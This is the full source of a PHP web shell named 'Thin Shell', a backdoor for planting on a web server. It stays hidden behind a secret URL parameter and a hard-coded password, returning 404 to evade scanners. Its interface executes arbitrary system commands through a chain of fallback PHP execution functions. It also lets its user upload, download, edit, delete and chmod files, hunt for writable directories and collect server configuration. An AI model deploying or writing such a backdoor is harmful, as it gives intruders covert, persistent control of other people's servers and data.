<?php
/* Thin Shell v1.0 — single file, no deps */
error_reporting(0); @ini_set('display_errors','0'); @set_time_limit(0);

/* ========== CONFIG ========== */
$P_T = 't';        // required param name (anti-scan)
$V_T = 'x7k2m9';         // required value ('' = any, but param must be present)
$P_K = 'k';        // password param name
$AUTH_KEY = 'kuncirahasia';    // '' = passwordless; set string to require ?k=KEY
/* =========================== */

$tv = $_GET[$P_T] ?? $_POST[$P_T] ?? null;
if ($tv === null) { http_response_code(404); exit; }
if ($V_T !== '' && $tv !== $V_T) { http_response_code(404); exit; }
if ($AUTH_KEY !== '') {
    $kv = $_GET[$P_K] ?? $_POST[$P_K] ?? null;
    if ($kv === null || !hash_equals($AUTH_KEY, (string)$kv)) { http_response_code(404); exit; }
}

function uq($e = []) {
    global $P_T, $P_K;
    $q = [$P_T => $_GET[$P_T] ?? $_POST[$P_T]];
    $kv = $_GET[$P_K] ?? $_POST[$P_K] ?? null;
    if ($kv !== null) $q[$P_K] = $kv;
    foreach ($e as $a => $b) $q[$a] = $b;
    return '?' . http_build_query($q);
}
function h($s) { return htmlspecialchars((string)$s, ENT_QUOTES, 'UTF-8'); }
function cwd_get() {
    $d = $_REQUEST['d'] ?? null;
    if ($d === null) $d = getcwd();
    $r = @realpath($d);
    return $r ?: rtrim(str_replace('\\','/',(string)$d),'/') ?: '/';
}
function is_self($p) { return @realpath($p) === @realpath(__FILE__); }
function rmrf($p) {
    if (is_link($p) || !is_dir($p)) return @unlink($p);
    foreach (scandir($p) as $x) { if ($x === '.' || $x === '..') continue; rmrf($p . '/' . $x); }
    return @rmdir($p);
}
function run_cmd($cmd) {
    $cmd .= ' 2>&1';
    if (function_exists('shell_exec')) return (string)@shell_exec($cmd);
    if (function_exists('exec')) { @exec($cmd, $o); return implode("\n", (array)$o); }
    if (function_exists('system')) { ob_start(); @system($cmd); return ob_get_clean(); }
    if (function_exists('passthru')) { ob_start(); @passthru($cmd); return ob_get_clean(); }
    if (function_exists('popen')) { $h = @popen($cmd,'r'); if(!$h)return''; $o=''; while(!feof($h))$o.=fread($h,4096); pclose($h); return $o; }
    if (function_exists('proc_open')) {
        $p = @proc_open($cmd, [1=>['pipe','w'],2=>['pipe','w']], $pi);
        if (!is_resource($p)) return '';
        $o = stream_get_contents($pi[1]) . stream_get_contents($pi[2]);
        fclose($pi[1]); fclose($pi[2]); proc_close($p); return $o;
    }
    return '[no exec function available]';
}
function fs($n) {
    $n = (int)$n;
    if ($n >= 1073741824) return round($n/1073741824,2).'G';
    if ($n >= 1048576)    return round($n/1048576,1).'M';
    if ($n >= 1024)       return round($n/1024,1).'K';
    return $n.'B';
}
function perm($f) { return substr(sprintf('%o', @fileperms($f)), -4); }
function syst() {
    return [
        'PHP' => PHP_VERSION,
        'SAPI' => PHP_SAPI,
        'OS' => PHP_OS,
        'Kernel' => function_exists('php_uname') ? php_uname('r') : '?',
        'Hostname' => function_exists('gethostname') ? gethostname() : '?',
        'User' => function_exists('posix_getpwuid') ? (posix_getpwuid(posix_geteuid())['name'] ?? '?') : (function_exists('get_current_user') ? get_current_user() : '?'),
        'UID' => function_exists('posix_geteuid') ? posix_geteuid() : '?',
        'CWD' => getcwd(),
        'Doc root' => $_SERVER['DOCUMENT_ROOT'] ?? '?',
        'Server' => $_SERVER['SERVER_SOFTWARE'] ?? '?',
        'Server IP' => $_SERVER['SERVER_ADDR'] ?? '?',
        'Client IP' => $_SERVER['REMOTE_ADDR'] ?? '?',
        'disable_functions' => ini_get('disable_functions') ?: 'none',
        'open_basedir' => ini_get('open_basedir') ?: 'none',
        'file_uploads' => ini_get('file_uploads') ? 'on' : 'off',
        'upload_max_filesize' => ini_get('upload_max_filesize'),
        'post_max_size' => ini_get('post_max_size'),
        'memory_limit' => ini_get('memory_limit'),
        'max_execution_time' => ini_get('max_execution_time'),
        'Disk free' => function_exists('disk_free_space') ? fs(@disk_free_space('/')) : '?',
    ];
}

/* ========== ACTIONS ========== */
$msg = ''; $err = '';

if (isset($_GET['dl']) && @is_file($_GET['dl'])) {
    $size = @filesize($_GET['dl']);
    header('Content-Type: application/octet-stream');
    header('Content-Disposition: attachment; filename="' . basename($_GET['dl']) . '"');
    if ($size) header('Content-Length: ' . $size);
    @readfile($_GET['dl']);
    exit;
}

$d = cwd_get();

if (isset($_FILES['f']) && is_array($_FILES['f']) && ($_FILES['f']['tmp_name'] ?? '') !== '') {
    $name = basename($_FILES['f']['name']);
    $dest = $d . '/' . $name;
    $ok = false;
    if (is_uploaded_file($_FILES['f']['tmp_name'])) $ok = @move_uploaded_file($_FILES['f']['tmp_name'], $dest);
    if (!$ok) $ok = @copy($_FILES['f']['tmp_name'], $dest);
    if (!$ok) $ok = @file_put_contents($dest, @file_get_contents($_FILES['f']['tmp_name'])) !== false;
    $ok ? ($msg = "uploaded: $name") : ($err = "upload failed: $name");
}

if (isset($_POST['op'])) {
    $op = (string)$_POST['op'];
    $name = basename((string)($_POST['name'] ?? ''));
    $target = $name !== '' ? $d . '/' . $name : $d;
    if ($op === 'mkdir') {
        $n = basename((string)($_POST['new'] ?? ''));
        if ($n !== '' && @mkdir($d . '/' . $n)) $msg = "mkdir: $n"; else $err = 'mkdir failed';
    } elseif ($op === 'newfile') {
        $n = basename((string)($_POST['new'] ?? ''));
        if ($n !== '' && @file_put_contents($d . '/' . $n, '') !== false) $msg = "new file: $n"; else $err = 'create failed';
    } elseif ($op === 'del' && $name !== '') {
        if (is_self($target)) $err = 'cannot delete self';
        else { $ok = is_dir($target) ? rmrf($target) : @unlink($target); $ok ? ($msg = "deleted: $name") : ($err = 'delete failed'); }
    } elseif ($op === 'rename' && $name !== '') {
        $n = basename((string)($_POST['new'] ?? ''));
        if ($n !== '' && @rename($target, $d . '/' . $n)) $msg = "renamed: $name -> $n"; else $err = 'rename failed';
    } elseif ($op === 'chmod' && $name !== '') {
        $m = (string)($_POST['mode'] ?? '');
        if ($m !== '' && @chmod($target, octdec($m))) $msg = "chmod $m: $name"; else $err = 'chmod failed';
    }
}

if (isset($_POST['save_file']) && isset($_POST['fpath'])) {
    $p = (string)$_POST['fpath'];
    if (@file_put_contents($p, (string)($_POST['fdata'] ?? '')) !== false) $msg = 'saved: ' . basename($p);
    else $err = 'save failed';
}

/* ========== VIEW DATA ========== */
$view = $_GET['v'] ?? 'files';
if (isset($_GET['edit'])) $view = 'edit';

$edit_path = null; $edit_content = '';
if ($view === 'edit' && isset($_GET['edit']) && @is_file($_GET['edit'])) {
    $edit_path = $_GET['edit'];
    $sz = @filesize($edit_path);
    if ($sz > 2097152) { $err = "file too large ({$sz} bytes) — use download instead"; $view = 'files'; }
    else $edit_content = (string)@file_get_contents($edit_path);
}

$search_results = null;
if (isset($_GET['s']) && $_GET['s'] !== '') {
    $q = (string)$_GET['s'];
    $mode = ($_GET['m'] ?? 'name') === 'content' ? 'content' : 'name';
    $search_results = [];
    try {
        $it = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($d, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::SELF_FIRST);
        $it->setMaxDepth(6);
        $c = 0;
        foreach ($it as $f) {
            if (++$c > 20000) break;
            $p = $f->getPathname();
            if ($mode === 'name') {
                if (stripos(basename($p), $q) !== false) $search_results[] = $p;
            } else {
                if (!$f->isFile() || $f->getSize() > 4194304) continue;
                $body = @file_get_contents($p);
                if ($body !== false && stripos($body, $q) !== false) $search_results[] = $p;
            }
            if (count($search_results) >= 200) break;
        }
    } catch (Exception $e) {}
}

$cmd_out = null;
if (isset($_POST['cmd']) && $_POST['cmd'] !== '') $cmd_out = run_cmd((string)$_POST['cmd']);

$writable_dirs = null;
if (isset($_GET['findw'])) {
    $writable_dirs = [];
    try {
        $it = new RecursiveIteratorIterator(
            new RecursiveDirectoryIterator($d, FilesystemIterator::SKIP_DOTS),
            RecursiveIteratorIterator::SELF_FIRST);
        $it->setMaxDepth(4);
        $c = 0;
        foreach ($it as $f) {
            if (++$c > 20000) break;
            if ($f->isDir() && @is_writable($f->getPathname())) $writable_dirs[] = $f->getPathname();
            if (count($writable_dirs) >= 200) break;
        }
    } catch (Exception $e) {}
}

$parts = explode('/', trim($d, '/'));
if ($d === '/') $parts = [];
?><!DOCTYPE html>
<html lang="en"><head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>sh</title>
<style>
*{box-sizing:border-box}
body{margin:0;background:#0a0a0a;color:#c8ffc8;font:13px/1.45 ui-monospace,Menlo,Consolas,monospace}
a{color:#5ff;text-decoration:none}
a:hover{text-decoration:underline}
button{background:#1a1a1a;color:#c8ffc8;border:1px solid #333;padding:3px 9px;font:inherit;cursor:pointer;border-radius:3px;font-size:12px}
button:hover{background:#252525;border-color:#5f5}
button.dang{color:#f88;border-color:#522}
button.dang:hover{background:#211;border-color:#f55}
input,textarea,select{background:#111;color:#c8ffc8;border:1px solid #333;padding:4px 7px;font:inherit;border-radius:3px;font-size:12px}
input:focus,textarea:focus{outline:none;border-color:#5f5}
textarea{width:100%;resize:vertical;font-family:inherit}
.top{background:#111;border-bottom:1px solid #222;padding:8px 14px;display:flex;align-items:center;gap:14px;flex-wrap:wrap;font-size:12px}
.top .brand{color:#5f5;font-weight:bold;letter-spacing:1px}
.top .meta{color:#666}
.tabs{background:#0d0d0d;border-bottom:1px solid #222;padding:0 14px;display:flex;gap:1px;font-size:12px;overflow-x:auto}
.tabs a{padding:9px 14px;color:#888;border-bottom:2px solid transparent;white-space:nowrap}
.tabs a.on{color:#5f5;border-bottom-color:#5f5}
.tabs a:hover{color:#aaa;text-decoration:none}
.wrap{padding:14px;max-width:1400px;margin:0 auto}
.toolbar{display:flex;gap:6px;flex-wrap:wrap;margin-bottom:10px;align-items:center}
.crumb{margin-bottom:10px;font-size:12px;color:#888;word-break:break-all}
.crumb a{color:#5ff;padding:0 2px}
table{width:100%;border-collapse:collapse;font-size:12px}
th,td{padding:6px 10px;text-align:left;border-bottom:1px solid #1a1a1a;vertical-align:middle}
th{background:#111;color:#777;font-weight:normal;font-size:11px;text-transform:uppercase;letter-spacing:.5px}
tr:hover td{background:#0e0e0e}
td.a{white-space:nowrap;text-align:right}
td.a button,td.a a{font-size:11px;padding:2px 7px;margin-left:2px}
td.n{word-break:break-all}
.dir{color:#ff5;font-weight:bold}
.self{color:#f55;font-style:italic}
.msg{background:#112;border-left:3px solid #5f5;padding:8px 12px;margin-bottom:12px;font-size:12px;border-radius:2px}
.err{background:#110;border-left:3px solid #f55;padding:8px 12px;margin-bottom:12px;font-size:12px;color:#f88;border-radius:2px}
pre{background:#000;border:1px solid #222;padding:10px;overflow:auto;max-height:65vh;font-size:12px;border-radius:3px;margin:0;white-space:pre-wrap;word-break:break-all}
.section{background:#0d0d0d;border:1px solid #222;border-radius:4px;padding:12px;margin-bottom:12px}
.section h3{margin:0 0 10px;font-size:11px;color:#5f5;font-weight:normal;text-transform:uppercase;letter-spacing:1px}
.row{display:flex;gap:6px;flex-wrap:wrap;align-items:center;margin-bottom:8px}
.row input[type=text],.row input[type=search]{flex:1;min-width:180px}
.kv{display:grid;grid-template-columns:220px 1fr;gap:3px 14px;font-size:12px;font-family:inherit}
.kv .k{color:#777}
.kv .v{color:#c8ffc8;word-break:break-all}
.muted{color:#666;font-size:11px}
.foot{padding:12px 14px;text-align:center;color:#333;font-size:11px}
.hide{display:none}
@media(max-width:640px){
    .col-size,.col-perm{display:none}
    th.col-size,th.col-perm{display:none}
    .kv{grid-template-columns:120px 1fr;font-size:11px}
}
</style>
</head><body>

<div class="top">
    <span class="brand">$ thin</span>
    <span class="meta"><?=h(PHP_OS)?> · php <?=h(PHP_VERSION)?> · uid <?=function_exists('posix_geteuid')?posix_geteuid():'?'?></span>
    <span class="meta"><?=h($_SERVER['SERVER_ADDR'] ?? '?')?></span>
</div>

<nav class="tabs">
    <a href="<?=h(uq(['v'=>'files','d'=>$d]))?>" class="<?=$view==='files'||$view==='edit'?'on':''?>">Files</a>
    <a href="<?=h(uq(['v'=>'cmd','d'=>$d]))?>" class="<?=$view==='cmd'?'on':''?>">Command</a>
    <a href="<?=h(uq(['v'=>'info','d'=>$d]))?>" class="<?=$view==='info'?'on':''?>">Info</a>
    <a href="<?=h(uq(['v'=>'search','d'=>$d]))?>" class="<?=$view==='search'?'on':''?>">Search</a>
</nav>

<div class="wrap">
<?php if ($msg): ?><div class="msg"><?=h($msg)?></div><?php endif; ?>
<?php if ($err): ?><div class="err"><?=h($err)?></div><?php endif; ?>

<?php if ($view === 'files' || $view === 'edit'): ?>
<div class="crumb">
    <a href="<?=h(uq(['v'=>'files','d'=>'/']))?>">/</a>
    <?php $acc = ''; foreach ($parts as $p): $acc .= '/' . $p; ?>
        <a href="<?=h(uq(['v'=>'files','d'=>$acc]))?>"><?=h($p)?></a>/
    <?php endforeach; ?>
</div>
<?php endif; ?>

<?php if ($view === 'files'): ?>
<div class="section">
    <div class="row">
        <form method="post" style="display:flex;gap:4px;flex:1;min-width:220px">
            <input type="hidden" name="op" value="newfile">
            <input type="text" name="new" placeholder="new file name" required>
            <button>+ file</button>
        </form>
        <form method="post" style="display:flex;gap:4px;flex:1;min-width:220px">
            <input type="hidden" name="op" value="mkdir">
            <input type="text" name="new" placeholder="new folder name" required>
            <button>+ dir</button>
        </form>
    </div>
    <div class="row">
        <form method="post" enctype="multipart/form-data" style="display:flex;gap:4px;flex:1;min-width:220px">
            <input type="file" name="f" style="flex:1;min-width:120px">
            <button>upload</button>
        </form>
        <a href="<?=h(uq(['v'=>'files','d'=>$d,'findw'=>1]))?>"><button type="button">find writable</button></a>
    </div>
    <?php if ($writable_dirs !== null): ?>
        <div style="margin-top:8px">
            <div class="muted"><?=count($writable_dirs)?> writable dir(s) found under <?=h($d)?></div>
            <div style="max-height:200px;overflow:auto;margin-top:6px">
            <?php foreach (array_slice($writable_dirs, 0, 150) as $wd): ?>
                <div><a href="<?=h(uq(['v'=>'files','d'=>$wd]))?>"><?=h($wd)?></a></div>
            <?php endforeach; ?>
            <?php if (count($writable_dirs) > 150): ?><div class="muted">... +<?=count($writable_dirs)-150?> more</div><?php endif; ?>
            </div>
        </div>
    <?php endif; ?>
</div>

<table>
<thead><tr>
    <th>Name</th>
    <th class="col-size" style="width:80px;text-align:right">Size</th>
    <th class="col-perm" style="width:70px">Perm</th>
    <th style="width:1%;text-align:right">Actions</th>
</tr></thead>
<tbody>
<?php
$items = @scandir($d);
if ($items === false) { $items = []; $err = 'cannot read directory'; }
$dirs = []; $files = [];
foreach ($items as $x) {
    if ($x === '.' || $x === '..') continue;
    if (is_dir($d . '/' . $x)) $dirs[] = $x; else $files[] = $x;
}
sort($dirs); sort($files);
$all = array_merge($dirs, $files);
if (empty($all)): ?>
<tr><td colspan="4" class="muted" style="text-align:center;padding:20px">empty directory</td></tr>
<?php else: foreach ($all as $x):
    $full = $d . '/' . $x;
    $is_dir = is_dir($full);
    $self_ = is_self($full);
    $sz = $is_dir ? '—' : fs(@filesize($full));
    $pm = perm($full);
    $cls = $is_dir ? 'dir' : ($self_ ? 'self' : '');
    $icon = $is_dir ? '▸' : ($self_ ? '◆' : '·');
?>
<tr>
    <td class="n <?=$cls?>">
        <?php if ($is_dir): ?>
            <a href="<?=h(uq(['v'=>'files','d'=>$full]))?>"><?=h($x)?>/</a>
        <?php else: ?>
            <?=h($icon)?> <?=h($x)?>
        <?php endif; ?>
    </td>
    <td class="col-size" style="text-align:right;color:#888"><?=h($sz)?></td>
    <td class="col-perm" style="color:#888;font-size:11px"><?=h($pm)?></td>
    <td class="a">
        <?php if (!$is_dir): ?>
            <a href="<?=h(uq(['v'=>'edit','d'=>$d,'edit'=>$full]))?>"><button type="button">edit</button></a>
            <a href="<?=h(uq(['dl'=>$full]))?>"><button type="button">dl</button></a>
        <?php endif; ?>
        <button type="button" onclick="act('rename', <?=h(json_encode($x))?>)">rn</button>
        <button type="button" onclick="act('chmod', <?=h(json_encode($x))?>)">chmod</button>
        <?php if (!$self_): ?>
            <button type="button" class="dang" onclick="act('del', <?=h(json_encode($x))?>)">del</button>
        <?php endif; ?>
    </td>
</tr>
<?php endforeach; endif; ?>
</tbody>
</table>
<?php endif; ?>

<?php if ($view === 'edit' && $edit_path !== null): ?>
<div class="section">
    <div class="row" style="justify-content:space-between">
        <div style="color:#5f5">editing: <strong><?=h(basename($edit_path))?></strong> <span class="muted">(<?=fs(@filesize($edit_path))?> · <?=h(perm($edit_path))?>)</span></div>
        <a href="<?=h(uq(['v'=>'files','d'=>$d]))?>"><button type="button">← back</button></a>
    </div>
    <form method="post">
        <input type="hidden" name="fpath" value="<?=h($edit_path)?>">
        <textarea name="fdata" rows="22" spellcheck="false" style="font-family:ui-monospace,Menlo,monospace"><?=h($edit_content)?></textarea>
        <div style="margin-top:8px;display:flex;gap:8px;align-items:center">
            <button name="save_file" value="1">save</button>
            <span class="muted">path: <?=h($edit_path)?></span>
        </div>
    </form>
</div>
<?php endif; ?>

<?php if ($view === 'cmd'): ?>
<div class="section">
    <h3>Command</h3>
    <form method="post">
        <div class="row">
            <input type="text" name="cmd" placeholder="id; uname -a" autofocus value="<?=h($_POST['cmd'] ?? '')?>">
            <button>run</button>
        </div>
    </form>
    <?php if ($cmd_out !== null): ?>
        <pre><?=h($cmd_out === '' ? '[empty output]' : $cmd_out)?></pre>
    <?php endif; ?>
    <div class="muted" style="margin-top:8px">
        using:
        <?php
        $found = 'none';
        foreach (['shell_exec','exec','system','passthru','popen','proc_open'] as $f)
            if (function_exists($f)) { $found = $f; break; }
        echo h($found);
        ?>
    </div>
</div>
<?php endif; ?>

<?php if ($view === 'info'): ?>
<div class="section">
    <h3>Server Info</h3>
    <div class="kv">
    <?php foreach (syst() as $k => $v): ?>
        <div class="k"><?=h($k)?></div>
        <div class="v"><?=h($v)?></div>
    <?php endforeach; ?>
    </div>
</div>
<?php endif; ?>

<?php if ($view === 'search'): ?>
<div class="section">
    <h3>Search</h3>
    <form method="get">
        <input type="hidden" name="<?=h($P_T)?>" value="<?=h($_GET[$P_T] ?? '')?>">
        <?php if (isset($_GET[$P_K])): ?><input type="hidden" name="<?=h($P_K)?>" value="<?=h($_GET[$P_K])?>"><?php endif; ?>
        <input type="hidden" name="v" value="search">
        <input type="hidden" name="d" value="<?=h($d)?>">
        <div class="row">
            <input type="search" name="s" placeholder="pattern" value="<?=h($_GET['s'] ?? '')?>" autofocus>
            <select name="m">
                <option value="name" <?=(($_GET['m'] ?? 'name')==='name')?'selected':''?>>by name</option>
                <option value="content" <?=(($_GET['m'] ?? '')==='content')?'selected':''?>>by content</option>
            </select>
            <button>search</button>
        </div>
        <div class="muted">root: <?=h($d)?></div>
    </form>
    <?php if ($search_results !== null): ?>
        <div style="margin-top:10px;color:#888;font-size:12px"><?=count($search_results)?> result(s)</div>
        <pre style="margin-top:6px"><?php
        foreach (array_slice($search_results, 0, 200) as $r) echo h($r) . "\n";
        if (count($search_results) >= 200) echo "... truncated\n";
        if (empty($search_results)) echo "(no matches)";
        ?></pre>
    <?php endif; ?>
</div>
<?php endif; ?>

</div>

<form id="actform" method="post" class="hide">
    <input type="hidden" name="op">
    <input type="hidden" name="name">
    <input type="hidden" name="new">
    <input type="hidden" name="mode">
</form>
<script>
function act(op, name) {
    var f = document.getElementById('actform');
    f.op.value = op;
    f.name.value = name;
    f.new.value = '';
    f.mode.value = '';
    if (op === 'del') {
        if (!confirm('delete "' + name + '"?')) return;
    } else if (op === 'rename') {
        var n = prompt('rename "' + name + '" to:', name);
        if (!n || n === name) return;
        f.new.value = n;
    } else if (op === 'chmod') {
        var m = prompt('chmod (octal)', '0644');
        if (!m) return;
        f.mode.value = m;
    }
    f.submit();
}
</script>

<div class="foot">thin shell · single file</div>
</body></html>
